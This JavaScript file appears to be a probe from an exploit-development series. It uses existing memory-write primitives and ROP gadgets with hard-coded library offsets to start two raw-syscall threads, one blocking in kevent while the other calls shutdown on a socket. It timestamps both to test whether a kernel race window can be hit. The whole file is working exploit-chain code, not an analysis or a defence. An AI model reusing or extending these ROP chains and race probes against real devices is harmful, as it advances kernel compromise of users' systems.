// probe118 — can a kevent waiter run concurrently with a shutdown syscall?
//
// probe111/114/115: the waiter always woke (hret=1) but never reclaimed in
// time. Affinity cannot be pinned (probe116/117). This measures the actual
// concurrency with timestamps:
//   T2 blocks in kevent(kq) on the driver S.
//   T1 calls shutdown(S, SHUT_RDWR) (which activates the knote loop).
//   T2 on wake: clock_gettime(CLOCK_MONOTONIC) -> tsB, exit.
//   T1 after shutdown returns: clock_gettime -> tsA, exit.
// If tsB < tsA the waiter ran before the shutdown syscall returned, i.e.
// concurrently inside the window; if tsB > tsA (or tsB == 0) the wake was
// serialized after the peer write and the race design cannot work as is.
const P118_CLOCK_MONOTONIC = 4;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const NLC = b + 0x1d570;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };

  const sv = m(16);
  write32(sv + 8, 0xffffffff);
  const ch = m(0x20);
  write16(ch + 8, -1);
  write16(ch + 10, 1);
  const evbuf = m(0x20);
  const tsA = m(16); // T1: after shutdown
  const tsB = m(16); // T2: after kevent wake
  const ts4 = m(16);
  write64(ts4, 0);
  write64(ts4 + 8, 2000000);
  const ts5 = m(16);
  write64(ts5, 0);
  write64(ts5 + 8, 5000000);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (ptr, tag) => calls.push({ rax: 240, address: WRAP, args: [ptr, 0, 0, 0, 0, 0], tag });

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: NLC, args: [-1, 0x20000024, sv, 12], tag: 'link24' });

  const kqSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });
  {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, sv, MOV_EDI,
        t.pop_rsi, ch, STORE_EDI,
        t.pop_rdi, kqSlot, MOV_EDI,
        t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
        KEVENT,
        t.pop_rdi, self, t.store_rax,
      ],
      tag: 'attach',
    });
  }

  // T2: block, then timestamp
  const st2 = m(0x800);
  emit(st2 + 0x400, [
    t.pop_rax, 363,
    t.pop_rdi, kqSlot, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf, t.pop_r8, 1, t.pop_r9, 0,
    KEVENT,
    t.pop_rax, 232,
    t.pop_rdi, P118_CLOCK_MONOTONIC,
    t.pop_rsi, tsB,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rdi, 0, THR_EXIT,
  ]);
  const pWait = mkThread(st2, 0x400);

  // T1: shutdown then timestamp
  const st1 = m(0x800);
  emit(st1 + 0x400, [
    t.pop_rax, 134,
    t.pop_rdi, sv, MOV_EDI,
    t.pop_rsi, 2,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rax, 232,
    t.pop_rdi, P118_CLOCK_MONOTONIC,
    t.pop_rsi, tsA,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rdi, 0, THR_EXIT,
  ]);
  const pHammer = mkThread(st1, 0x400);

  calls.push({ address: THR, args: [pWait, 0x68], tag: 'thr_wait' });
  sleep(ts4, 'settle_wait');
  calls.push({ address: THR, args: [pHammer, 0x68], tag: 'thr_shutdown' });
  sleep(ts5, 'tail');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'tsA', addr: tsA, length: 16 },
    { tag: 'tsB', addr: tsB, length: 16 },
  ];
  return calls;
}
